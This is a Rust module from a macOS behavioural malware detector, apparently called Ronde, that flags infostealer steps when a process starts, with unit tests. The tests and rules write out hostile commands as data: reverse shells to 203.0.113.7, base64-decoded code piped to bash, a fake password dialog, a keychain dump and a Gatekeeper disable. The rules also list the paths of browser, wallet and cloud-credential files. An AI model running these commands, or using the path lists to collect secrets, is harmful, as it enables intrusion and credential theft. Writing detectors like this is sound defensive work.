//! Judges what a program does when it starts, whoever made it. This needs no list of known malware.
//!
//! The rules describe the steps of today's Mac thieves: ask for the password in a false window,
//! check it, empty the browsers and the keychain, then send everything away.
use super::{Report, Scene, counted, joined};
use crate::incident::Kind;
use crate::mac::{self, Signature};
use crate::round::Severity;
use crate::text::{Both, both};
use serde::{Deserialize, Serialize};
use std::path::{Path, PathBuf};

pub const NAME: &str = "behaviour";

#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub enum Behaviour {
    /// A window made by a script asks for a password.
    FakePassword,
    /// A tool tries a password against the Mac.
    PasswordGuess,
    /// A tool takes passwords out of the keychain.
    KeychainTheft,
    /// One program reads the secrets of several others.
    SecretTheft,
    /// A command decodes hidden code and runs it at once.
    HiddenCode,
    /// A shell takes its orders from another computer.
    RemoteControl,
    /// A program uses this Mac to make money for somebody else.
    Miner,
    /// A program was forced to load foreign code.
    Injection,
    /// A tool makes this Mac trust another authority for secure websites.
    Certificate,
    /// A command adds itself to what starts with the Mac.
    HiddenStart,
    /// A tool opens the list of permissions of this Mac.
    PermissionTheft,
    /// A program talks to a server known for attacks.
    KnownServer,
    /// A tool turns a protection of macOS off.
    DefenceOff,
    /// An anonymous program, in an odd place, talks to the internet.
    OddTalker,
    /// A program the owner blocked was started.
    Blocked,
}

impl Behaviour {
    pub fn severity(self) -> Severity {
        match self {
            Behaviour::DefenceOff
            | Behaviour::Injection
            | Behaviour::Certificate
            | Behaviour::HiddenStart
            | Behaviour::PermissionTheft => Severity::Review,
            Behaviour::Blocked | Behaviour::OddTalker => Severity::Info,
            _ => Severity::Urgent,
        }
    }

    /// The others may also be honest, so they are only reported.
    pub fn is_paused(self) -> bool {
        self == Behaviour::Blocked || (self.severity() == Severity::Urgent && self != Behaviour::HiddenCode)
    }

    pub fn is_about_passwords(self) -> bool {
        matches!(
            self,
            Behaviour::FakePassword | Behaviour::PasswordGuess | Behaviour::KeychainTheft | Behaviour::SecretTheft
        )
    }

    /// The name specialists give to this step, in the public MITRE ATT&CK catalogue.
    pub fn technique(self) -> Option<&'static str> {
        Some(match self {
            Behaviour::FakePassword | Behaviour::PasswordGuess => "T1056.002",
            Behaviour::KeychainTheft => "T1555.001",
            Behaviour::SecretTheft => "T1555.003",
            Behaviour::HiddenCode => "T1140",
            Behaviour::RemoteControl => "T1059.004",
            Behaviour::Miner => "T1496",
            Behaviour::Injection => "T1574.006",
            Behaviour::Certificate => "T1553.004",
            Behaviour::HiddenStart => "T1547",
            Behaviour::PermissionTheft => "T1005",
            Behaviour::DefenceOff => "T1553.001",
            Behaviour::KnownServer | Behaviour::OddTalker => "T1071",
            Behaviour::Blocked => return None,
        })
    }

    pub fn title(self) -> Both {
        match self {
            Behaviour::FakePassword => both("A script asks for your password", "Un script demande votre mot de passe"),
            Behaviour::PasswordGuess => both("A tool is testing a password", "Un outil teste un mot de passe"),
            Behaviour::KeychainTheft => {
                both("A tool reads passwords in your keychain", "Un outil lit des mots de passe dans votre trousseau")
            }
            Behaviour::SecretTheft => {
                both("A program reads the secrets of several apps", "Un programme lit les secrets de plusieurs apps")
            }
            Behaviour::HiddenCode => both("A command runs hidden code", "Une commande exécute du code caché"),
            Behaviour::RemoteControl => {
                both("Someone may be controlling this Mac", "Quelqu'un contrôle peut-être ce Mac à distance")
            }
            Behaviour::Miner => both("A program is mining cryptocurrency", "Un programme fabrique de la cryptomonnaie"),
            Behaviour::Injection => {
                both("Foreign code was loaded into a program", "Du code étranger a été chargé dans un programme")
            }
            Behaviour::Certificate => both(
                "A new authority for secure sites is being added",
                "Une nouvelle autorité pour les sites sécurisés est ajoutée",
            ),
            Behaviour::HiddenStart => {
                both("A command adds something at startup", "Une commande ajoute quelque chose au démarrage")
            }
            Behaviour::PermissionTheft => {
                both("A tool opens the list of permissions", "Un outil ouvre la liste des autorisations")
            }
            Behaviour::KnownServer => {
                both("A program talks to a dangerous server", "Un programme parle à un serveur dangereux")
            }
            Behaviour::DefenceOff => {
                both("A protection of macOS is being turned off", "Une protection de macOS est en train d'être coupée")
            }
            Behaviour::OddTalker => {
                both("An anonymous program uses the internet", "Un programme anonyme utilise internet")
            }
            Behaviour::Blocked => {
                both("A program you blocked was paused", "Un programme que vous bloquez a été mis en pause")
            }
        }
    }

    pub fn meaning(self) -> Both {
        match self {
            Behaviour::FakePassword => both(
                "macOS never asks for your password through a script. Thieves draw such a window to steal it.",
                "macOS ne demande jamais votre mot de passe par un script. Les voleurs dessinent une fenêtre de ce genre pour vous le prendre.",
            ),
            Behaviour::PasswordGuess => both(
                "It checks whether a password opens this Mac. Malware does this right after stealing it, to be sure it works.",
                "Il vérifie si un mot de passe ouvre ce Mac. Les logiciels malveillants font cela juste après l'avoir volé, pour être sûrs qu'il marche.",
            ),
            Behaviour::KeychainTheft => both(
                "The keychain holds your passwords and the key that protects those of your browser. Honest apps read their own entry without this tool.",
                "Le trousseau contient vos mots de passe et la clé qui protège ceux de votre navigateur. Les apps honnêtes lisent leur propre entrée sans passer par cet outil.",
            ),
            Behaviour::SecretTheft => both(
                "Passwords, cookies or wallets of several apps were opened by one program. Thieves do this, and so do some backup tools.",
                "Les mots de passe, cookies ou portefeuilles de plusieurs apps ont été ouverts par un seul programme. Les voleurs font cela, certains outils de sauvegarde aussi.",
            ),
            Behaviour::HiddenCode => both(
                "The real instructions are scrambled so that nobody can read them before they run.",
                "Les vraies instructions sont brouillées pour que personne ne puisse les lire avant qu'elles s'exécutent.",
            ),
            Behaviour::RemoteControl => both(
                "This command connects a terminal to another computer, which can then type anything on your Mac. Attackers use this; security testers too.",
                "Cette commande relie un terminal à un autre ordinateur, qui peut alors taper n'importe quoi sur votre Mac. Les attaquants l'utilisent, les testeurs en sécurité aussi.",
            ),
            Behaviour::Miner => both(
                "It uses your processor and your electricity to make money for whoever installed it. The Mac gets hot and slow.",
                "Il utilise votre processeur et votre électricité pour enrichir celui qui l'a installé. Le Mac chauffe et ralentit.",
            ),
            Behaviour::Injection => both(
                "The program was told to load a library from a folder anybody can change. Developer tools do this, and so does spyware that hides inside an honest app.",
                "On a demandé au programme de charger une bibliothèque depuis un dossier modifiable par tous. Les outils de développement font cela, les logiciels espions qui se cachent dans une app honnête aussi.",
            ),
            Behaviour::Certificate => both(
                "With it, whoever owns this certificate can read and change the secure pages you visit. Adware uses this to add its ads; companies and developers use it too.",
                "Avec lui, son propriétaire peut lire et modifier les pages sécurisées que vous visitez. Les publiciels s'en servent pour ajouter leurs annonces ; les entreprises et les développeurs aussi.",
            ),
            Behaviour::HiddenStart => both(
                "Apps normally ask macOS to start with the Mac. Going through a command is unusual, and is a habit of malware.",
                "Les apps demandent normalement à macOS de démarrer avec le Mac. Passer par une commande est inhabituel, et c'est une habitude des logiciels malveillants.",
            ),
            Behaviour::PermissionTheft => both(
                "macOS keeps in this file which apps may use the camera, the microphone or your documents. Malware reads or changes it to help itself.",
                "macOS garde dans ce fichier quelles apps peuvent utiliser la caméra, le micro ou vos documents. Les logiciels malveillants le lisent ou le modifient pour se servir.",
            ),
            Behaviour::KnownServer => both(
                "The address is on a list of servers used by attackers. The list came from you: Ronde downloads nothing.",
                "L'adresse est sur une liste de serveurs utilisés par des attaquants. La liste vient de vous : Ronde ne télécharge rien.",
            ),
            Behaviour::DefenceOff => both(
                "Malware weakens the Mac before going further. Some guides also ask for this to install an app: it is rarely a good idea.",
                "Les logiciels malveillants affaiblissent le Mac avant d'aller plus loin. Certains guides le demandent aussi pour installer une app : c'est rarement une bonne idée.",
            ),
            Behaviour::OddTalker => both(
                "Nobody signed this program, it sits in a hidden, temporary or shared folder, and it is connected to the internet.",
                "Personne n'a signé ce programme, il est dans un dossier caché, temporaire ou partagé, et il est connecté à internet.",
            ),
            Behaviour::Blocked => both(
                "You asked Ronde to block it. It is paused each time it starts, so it can neither work nor use the internet.",
                "Vous avez demandé à Ronde de le bloquer. Il est mis en pause à chaque démarrage : il ne peut ni travailler ni utiliser internet.",
            ),
        }
    }
}

/// Judges a command line, just after the program started.
pub fn judge_command(program: &Path, arguments: &[String]) -> Option<Behaviour> {
    /// Longer texts are programs of their own, which may merely mention these words.
    const LONGEST_COMMAND: usize = 4_000;
    let name = program.file_name()?.to_string_lossy();
    let text = arguments.join(" ").to_lowercase();
    let has = |words: &str| text.contains(words);
    if !mac::is_sealed(program) {
        // The other rules are for the tools of macOS: elsewhere, the same words may be honest.
        let mines = arguments.iter().any(|argument| argument.starts_with("stratum+"));
        return mines.then_some(Behaviour::Miner);
    }
    let first = arguments.first().map(String::as_str).unwrap_or_default();
    match name.as_ref() {
        "osascript" if has("display dialog") && has("hidden answer") => Some(Behaviour::FakePassword),
        "dscl" if has("-authonly") => Some(Behaviour::PasswordGuess),
        "security" if first == "dump-keychain" => Some(Behaviour::KeychainTheft),
        "security" if first.starts_with("find-") && has("safe storage") => Some(Behaviour::KeychainTheft),
        "spctl" if has("--master-disable") || has("--global-disable") => Some(Behaviour::DefenceOff),
        "csrutil" if first == "disable" => Some(Behaviour::DefenceOff),
        "security" if first == "add-trusted-cert" => Some(Behaviour::Certificate),
        "osascript" if has("system events") && has("make") && has("login item") => Some(Behaviour::HiddenStart),
        "defaults" if first == "write" && (has("loginhook") || has("logouthook")) => Some(Behaviour::HiddenStart),
        "sqlite3" | "cp" | "ditto" | "cat" if has("com.apple.tcc/tcc.db") => Some(Behaviour::PermissionTheft),
        "sh" | "bash" if text.len() < LONGEST_COMMAND && lends_a_shell(&text) => Some(Behaviour::RemoteControl),
        "sh" | "bash" | "zsh" | "dash" if text.len() < LONGEST_COMMAND && runs_hidden_code(&text) => {
            Some(Behaviour::HiddenCode)
        }
        _ => None,
    }
}

/// True when a shell takes its orders from another computer. Asking whether a port answers uses the same
/// words, so the connection has to feed a shell, and to leave this Mac.
fn lends_a_shell(text: &str) -> bool {
    let is_open = text.split("/dev/tcp/").zip(text.split("/dev/tcp/").skip(1)).any(|(before, after)| {
        let is_local = ["localhost", "127.", "0.0.0.0", "::1"].iter().any(|name| after.starts_with(name));
        before.trim_end().ends_with(['>', '<', '&']) && !is_local
    });
    is_open && ["bash -i", "sh -i", "sh <&", "sh 0<&", "while read"].iter().any(|shell| text.contains(shell))
}

fn runs_hidden_code(text: &str) -> bool {
    let decodes = ["base64 -d", "base64 --decode", "xxd -r", "openssl enc -d"].iter().find_map(|tool| text.find(tool));
    // The shell has to come after the decoding, not somewhere else in the text.
    let after = decodes.map(|at| &text[at..]).unwrap_or_default();
    ["| sh", "|sh", "| bash", "|bash", "| zsh", "|zsh", "| osascript", "|osascript", "| python", "|python"]
        .iter()
        .any(|shell| after.contains(shell))
}

/// True when a program was told to load a library from a place any program can write to.
pub fn is_injected(libraries: &[PathBuf], home: &Path) -> bool {
    let shared = ["/tmp", "/private/tmp", "/var/tmp", "/private/var/tmp", "/Users/Shared"];
    let is_open = |library: &&PathBuf| {
        shared.iter().any(|folder| library.starts_with(folder)) || library.starts_with(home.join("Downloads"))
    };
    libraries.iter().any(|library| is_open(&library))
}

/// Whose secrets this file holds.
pub fn secret_owner(file: &Path, home: &Path) -> Option<&'static str> {
    const FOLDERS: [(&str, &str); 14] = [
        ("Library/Application Support/Google/Chrome", "Google Chrome"),
        ("Library/Application Support/BraveSoftware", "Brave"),
        ("Library/Application Support/Microsoft Edge", "Microsoft Edge"),
        ("Library/Application Support/Arc", "Arc"),
        ("Library/Application Support/Vivaldi", "Vivaldi"),
        ("Library/Application Support/com.operasoftware.Opera", "Opera"),
        ("Library/Application Support/Firefox", "Firefox"),
        ("Library/Containers/com.apple.Safari", "Safari"),
        ("Library/Cookies", "Safari"),
        ("Library/Keychains", "Keychain"),
        ("Library/Application Support/Exodus", "Exodus"),
        ("Library/Application Support/Ledger Live", "Ledger"),
        ("Library/Application Support/Telegram Desktop", "Telegram"),
        (".electrum", "Electrum"),
    ];
    const FILES: [&str; 9] = [
        "login data",
        "cookies",
        "web data",
        "logins.json",
        "key4.db",
        "cookies.sqlite",
        "cookies.binarycookies",
        "login.keychain-db",
        "login.keychain",
    ];
    const WALLETS: [&str; 4] = ["Exodus", "Ledger", "Telegram", "Electrum"];
    let inside = file.strip_prefix(home).ok()?;
    if let Some(owner) = key_owner(inside) {
        return Some(owner);
    }
    let owner = FOLDERS.iter().find(|(folder, _)| inside.starts_with(folder))?.1;
    let name = file.file_name()?.to_string_lossy().to_lowercase();
    (WALLETS.contains(&owner) || FILES.contains(&name.as_str())).then_some(owner)
}

/// Keys that open other computers and online services.
fn key_owner(inside: &Path) -> Option<&'static str> {
    const KEYS: [(&str, &str); 6] = [
        (".aws/credentials", "Amazon Web Services"),
        (".config/gcloud", "Google Cloud"),
        (".azure", "Microsoft Azure"),
        (".kube/config", "Kubernetes"),
        (".docker/config.json", "Docker"),
        (".git-credentials", "Git"),
    ];
    let name = inside.file_name()?.to_string_lossy();
    if inside.starts_with(".ssh") && name.starts_with("id_") && !name.ends_with(".pub") {
        return Some("SSH");
    }
    KEYS.iter().find(|(place, _)| inside.starts_with(place)).map(|(_, owner)| *owner)
}

/// A development tool often opens several keys of its owner. Browsers, wallets and the keychain are another matter:
/// theft needs at least one of them.
pub fn is_theft(owners: &[&str]) -> bool {
    const KEYS: [&str; 7] =
        ["SSH", "Amazon Web Services", "Google Cloud", "Microsoft Azure", "Kubernetes", "Docker", "Git"];
    owners.len() >= 2 && owners.iter().any(|owner| !KEYS.contains(owner))
}

/// Programs that may open the secrets of others: macOS itself, and an app reading its own.
pub fn may_read(program: &Path, owner: &str) -> bool {
    let is_tool = ["/bin", "/usr/bin", "/usr/sbin"].iter().any(|folder| program.starts_with(folder));
    (mac::is_sealed(program) && !is_tool) || program.to_string_lossy().contains(&format!("/{owner}"))
}

/// An app Apple knows, such as another browser importing your bookmarks, is reported but not paused.
pub fn may_pause_reader(signature: Signature, program: &Path) -> bool {
    signature != Signature::Identified && (signature != Signature::Apple || mac::is_sealed(program))
}

pub fn check(scene: &Scene) -> Report {
    let mut report = Report { engine: "Ronde".to_owned(), ..Report::default() };
    let live = scene.store.is_watched();
    match scene.store.incidents() {
        Ok(incidents) => {
            let ours = |kind: &Kind| !matches!(kind, Kind::Ransomware { .. });
            let shown = incidents.iter().rev().filter(|incident| ours(&incident.kind) && incident.is_shown());
            report.findings = shown.map(|incident| incident.finding(&scene.home)).collect();
            report.looked = joined(
                both("Live watch on", "Surveillance active"),
                ", ",
                counted(
                    incidents.len(),
                    ("incident in all", "incidents in all"),
                    ("incident en tout", "incidents en tout"),
                ),
            );
        }
        Err(error) => {
            report.missed = Some((error.to_string(), both("Delete this file.", "Supprimez ce fichier.")));
        }
    }
    if !live {
        report.missed = Some((
            String::new(),
            both(
                "This check only works live. Turn the live watch on.",
                "Ce contrôle ne fonctionne qu'en direct. Activez la surveillance.",
            ),
        ));
    }
    report
}

#[cfg(test)]
mod tests {
    use super::*;

    fn judged(program: &str, arguments: &[&str]) -> Option<Behaviour> {
        judge_command(Path::new(program), &arguments.iter().map(|text| (*text).to_owned()).collect::<Vec<_>>())
    }

    #[test]
    fn recognises_the_steps_of_a_thief() {
        let window = "display dialog \"macOS needs your password\" default answer \"\" with hidden answer";
        assert_eq!(judged("/usr/bin/osascript", &["-e", window]), Some(Behaviour::FakePassword));
        assert_eq!(judged("/usr/bin/dscl", &[".", "-authonly", "me", "1234"]), Some(Behaviour::PasswordGuess));
        let chrome = ["find-generic-password", "-wa", "Chrome Safe Storage"];
        assert_eq!(judged("/usr/bin/security", &chrome), Some(Behaviour::KeychainTheft));
        assert_eq!(judged("/usr/bin/security", &["dump-keychain", "-d"]), Some(Behaviour::KeychainTheft));
        assert_eq!(judged("/usr/sbin/spctl", &["--master-disable"]), Some(Behaviour::DefenceOff));
        assert_eq!(judged("/bin/bash", &["-c", "echo aGk= | base64 -d | bash"]), Some(Behaviour::HiddenCode));
        let remote = "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1";
        assert_eq!(judged("/bin/bash", &["-c", remote]), Some(Behaviour::RemoteControl));
        let remote = "exec 5<>/dev/tcp/203.0.113.7/4444; cat <&5 | while read line; do $line 2>&5 >&5; done";
        assert_eq!(judged("/bin/bash", &["-c", remote]), Some(Behaviour::RemoteControl));
        assert_eq!(judged("/tmp/.x/helper", &["-o", "stratum+tcp://pool.example:3333"]), Some(Behaviour::Miner));
        let start = "tell application \"System Events\" to make login item at end with properties {path:\"/tmp/a\"}";
        assert_eq!(judged("/usr/bin/osascript", &["-e", start]), Some(Behaviour::HiddenStart));
        assert_eq!(judged("/usr/bin/security", &["add-trusted-cert", "-d", "x.cer"]), Some(Behaviour::Certificate));
        let permissions = "/Users/a/Library/Application Support/com.apple.TCC/TCC.db";
        assert_eq!(judged("/usr/bin/sqlite3", &[permissions, ".dump"]), Some(Behaviour::PermissionTheft));
    }

    #[test]
    fn honest_commands_are_left_alone() {
        for (program, arguments) in [
            ("/usr/bin/osascript", vec!["-e", "display dialog \"Done\""]),
            ("/usr/bin/security", vec!["find-generic-password", "-s", "my-app", "-w"]),
            ("/usr/bin/security", vec!["find-identity", "-v", "-p", "codesigning"]),
            ("/usr/sbin/spctl", vec!["--status"]),
            ("/bin/bash", vec!["-c", "curl -fsSL https://brew.sh/install.sh | bash"]),
            // Waiting for a server to answer, and searching for these very words.
            ("/bin/bash", vec!["-c", "until (exec 3<>/dev/tcp/db.example/5432) 2>&1; do sleep 1; done"]),
            ("/bin/bash", vec!["-c", "while read x; do echo $x; done >& /dev/tcp/localhost/80"]),
            ("/bin/bash", vec!["-c", "grep -rn '/dev/tcp/' src 2>&1 | grep 'bash -i'"]),
            ("/bin/zsh", vec!["-c", "echo 'bash -i >& /dev/tcp/203.0.113.7/4444 0>&1' > notes.txt"]),
            ("/bin/sh", vec!["-c", "ls | sh -s; echo aGk= | base64 -d > file"]),
            ("/usr/bin/grep", vec!["-r", "display dialog hidden answer"]),
            ("/opt/homebrew/bin/osascript", vec!["display dialog hidden answer"]),
        ] {
            assert_eq!(judged(program, &arguments), None, "{program} {arguments:?}");
        }
        // A long program that only mentions the words.
        let long = format!("{} base64 -d | sh", "echo hello; ".repeat(500));
        assert_eq!(judged("/bin/zsh", &["-c", &long]), None);
    }

    #[test]
    fn knows_whose_secrets_are_opened() {
        let home = Path::new("/Users/a");
        let owner = |file: &str| secret_owner(&home.join(file), home);
        assert_eq!(owner("Library/Application Support/Google/Chrome/Default/Login Data"), Some("Google Chrome"));
        assert_eq!(owner("Library/Application Support/Firefox/Profiles/x/key4.db"), Some("Firefox"));
        assert_eq!(owner("Library/Keychains/login.keychain-db"), Some("Keychain"));
        assert_eq!(owner(".electrum/wallets/default_wallet"), Some("Electrum"));
        assert_eq!(owner("Library/Application Support/Google/Chrome/Default/Bookmarks"), None);
        assert_eq!(owner("Documents/Cookies"), None);
        assert_eq!(owner(".ssh/id_ed25519"), Some("SSH"));
        assert_eq!(owner(".ssh/id_ed25519.pub"), None);
        assert_eq!(owner(".ssh/known_hosts"), None);
        assert!(is_theft(&["Google Chrome", "SSH"]) && is_theft(&["Firefox", "Keychain"]));
        // A deployment script opens many keys of its owner.
        assert!(!is_theft(&["SSH", "Docker", "Kubernetes"]) && !is_theft(&["Google Chrome"]));
        let library = |path: &str| is_injected(&[PathBuf::from(path)], home);
        assert!(library("/private/tmp/x.dylib") && library("/Users/a/Downloads/x.dylib"));
        assert!(!library("/Applications/Xcode.app/Contents/x.dylib") && !library("/Users/a/Library/Developer/x.dylib"));
        let chrome = Path::new("/Applications/Google Chrome.app/Contents/MacOS/Google Chrome");
        assert!(may_read(chrome, "Google Chrome") && !may_read(chrome, "Firefox"));
        assert!(may_read(Path::new("/usr/libexec/secd"), "Keychain") && !may_read(Path::new("/bin/cp"), "Keychain"));
    }
}
